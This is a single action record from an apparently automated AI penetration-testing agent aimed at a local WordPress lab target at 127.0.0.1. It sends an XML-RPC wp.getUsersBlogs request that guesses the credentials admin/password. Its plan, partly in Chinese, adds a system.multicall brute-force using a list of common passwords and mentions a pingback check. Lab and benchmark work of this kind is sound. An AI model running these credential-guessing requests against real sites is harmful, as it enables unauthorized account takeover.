# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when response lists usernames via wp.getUsers or wp.getUsersBlogs; error means method not available, pivot to multicall brute","directly_call_identifier":"xmlrpc_get_users","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"\u003c?xml version=\"1.0\"?\u003e\u003cmethodCall\u003e\u003cmethodName\u003ewp.getUsersBlogs\u003c/methodName\u003e\u003cparams\u003e\u003cparam\u003e\u003cvalue\u003eadmin\u003c/value\u003e\u003c/param\u003e\u003cparam\u003e\u003cvalue\u003epassword\u003c/value\u003e\u003c/param\u003e\u003c/params\u003e\u003c/methodCall\u003e","content-type":"text/xml","keyword":"user","method":"POST","timeout":10,"url":"http://127.0.0.1:32818/xmlrpc.php"},"next_movements":[{"id":"brute_admin_weakpass","op":"DOING"},{"id":"check_xmlrpc_pingback","op":"DOING"},{"id":"read_xmlrpc_saved_response","op":"done"},{"content":"用xmlrpc system.multicall批量尝试admin常见密码(password/rock/melodic/mayhem/rocktune/admin123/letmein)","id":"xmlrpc_multicall_brute","op":"add"}]}
```

